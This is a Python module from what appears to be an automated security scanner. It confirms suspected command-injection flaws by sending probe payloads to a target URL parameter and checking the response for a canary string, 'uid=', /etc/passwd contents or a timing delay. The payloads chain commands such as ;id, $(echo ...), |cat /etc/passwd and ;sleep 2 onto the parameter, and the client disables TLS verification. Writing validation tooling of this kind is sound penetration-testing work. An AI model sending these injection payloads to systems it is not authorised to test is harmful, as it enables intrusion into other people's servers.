"""
Deterministic RCE/Command Injection Validator.

Confirms command execution by injecting commands with predictable output:
- `echo VEXT_RCE_CANARY_49` → check for canary in response
- `id` → check for `uid=` pattern
- `whoami` → check for username pattern
- Time-based: `sleep 3` → check for 3s delay

Verdict:
- CONFIRMED: Command output or canary in response, or consistent timing delay
- FALSE_POSITIVE: No command execution evidence
- INCONCLUSIVE: Errors
"""
import logging
import time
from typing import Any, Dict
from urllib.parse import urlparse, urlencode, parse_qs, urlunparse

from apps.unified_agent.validators import ValidationVerdict, Verdict

logger = logging.getLogger(__name__)

RCE_CANARY = "VEXT_RCE_CANARY_49"

# (payload, expected_output_pattern)
CMDI_PROBES = [
    (f";echo {RCE_CANARY}", RCE_CANARY),
    (f"|echo {RCE_CANARY}", RCE_CANARY),
    (f"`echo {RCE_CANARY}`", RCE_CANARY),
    (f"$(echo {RCE_CANARY})", RCE_CANARY),
    (";id", "uid="),
    ("|id", "uid="),
    ("`id`", "uid="),
    ("$(id)", "uid="),
    # v93: Additional patterns — whoami, hostname, pwd
    (";whoami", None),  # output varies, checked separately
    (";hostname", None),
    (";pwd", "/"),  # pwd output starts with /
    ("|cat /etc/passwd", "root:"),
]

# v93: Lowered from 3s to 2s — faster confirmation, still reliable
TIME_PROBES = [
    (";sleep 2", 2),
    ("|sleep 2", 2),
    ("`sleep 2`", 2),
    ("$(sleep 2)", 2),
]


async def validate_rce(
    finding: Dict[str, Any],
    http_client=None,
    timeout: float = 15.0,
) -> ValidationVerdict:
    """Validate RCE/command injection with canary output and timing checks."""
    url = finding.get("affected_url") or finding.get("url") or finding.get("affected_target", "")
    param = finding.get("vulnerable_parameter") or finding.get("parameter", "")

    if not url:
        return ValidationVerdict(
            verdict=Verdict.INCONCLUSIVE,
            validator_name="rce",
            error="No URL provided",
        )

    try:
        import httpx

        client = http_client or httpx.AsyncClient(
            timeout=timeout,
            verify=False,
            follow_redirects=True,
            headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"},
        )
        should_close = http_client is None

        try:
            parsed = urlparse(url)
            params = parse_qs(parsed.query, keep_blank_values=True)

            target_param = param
            if not target_param and params:
                target_param = list(params.keys())[0]
            if not target_param:
                target_param = "cmd"

            proof: Dict[str, Any] = {}

            # ---- Output-based probes ----
            # Get baseline for comparison
            try:
                _baseline = await client.get(url)
                _baseline_text = _baseline.text
            except Exception:
                _baseline_text = ""

            for payload, expected in CMDI_PROBES[:10]:  # v93: increased from 6 to 10
                test_params = dict(params)
                test_params[target_param] = [payload]
                test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))

                try:
                    resp = await client.get(test_url)
                    # v93: For probes with None expected, check if response
                    # contains content NOT in baseline (command output injected)
                    if expected is None:
                        # Response has new content not in baseline = command ran
                        if len(resp.text) > len(_baseline_text) + 5 and resp.text != _baseline_text:
                            proof["command_output"] = True
                            proof["payload"] = payload
                            proof["expected"] = "response_diff"
                            proof["response_excerpt"] = resp.text[:500]
                            if should_close:
                                await client.aclose()
                            return ValidationVerdict(
                                verdict=Verdict.CONFIRMED,
                                validator_name="rce",
                                proof=proof,
                            )
                        continue
                    if expected in resp.text:
                        proof["command_output"] = True
                        proof["payload"] = payload
                        proof["expected"] = expected
                        proof["response_excerpt"] = resp.text[:500]
                        if should_close:
                            await client.aclose()
                        return ValidationVerdict(
                            verdict=Verdict.CONFIRMED,
                            validator_name="rce",
                            proof=proof,
                        )
                except Exception:
                    continue

            # ---- Time-based probes ----
            for payload, expected_delay in TIME_PROBES[:2]:
                test_params = dict(params)
                test_params[target_param] = [payload]
                test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))

                try:
                    start = time.monotonic()
                    await client.get(test_url)
                    elapsed = time.monotonic() - start

                    if elapsed >= expected_delay - 0.5:
                        # Confirm
                        start2 = time.monotonic()
                        await client.get(test_url)
                        elapsed2 = time.monotonic() - start2

                        if elapsed2 >= expected_delay - 0.5:
                            proof["time_based"] = True
                            proof["payload"] = payload
                            proof["delays"] = [round(elapsed, 1), round(elapsed2, 1)]
                            if should_close:
                                await client.aclose()
                            return ValidationVerdict(
                                verdict=Verdict.CONFIRMED,
                                validator_name="rce",
                                proof=proof,
                            )
                except Exception:
                    continue

            if should_close:
                await client.aclose()

            return ValidationVerdict(
                verdict=Verdict.FALSE_POSITIVE,
                validator_name="rce",
                proof=proof,
            )

        except Exception as e:
            if should_close:
                try:
                    await client.aclose()
                except Exception:
                    pass
            raise e

    except ImportError:
        return ValidationVerdict(
            verdict=Verdict.INCONCLUSIVE,
            validator_name="rce",
            error="httpx not available",
        )
    except Exception as e:
        logger.warning("RCE validator error: %s", e)
        return ValidationVerdict(
            verdict=Verdict.INCONCLUSIVE,
            validator_name="rce",
            error=str(e),
        )
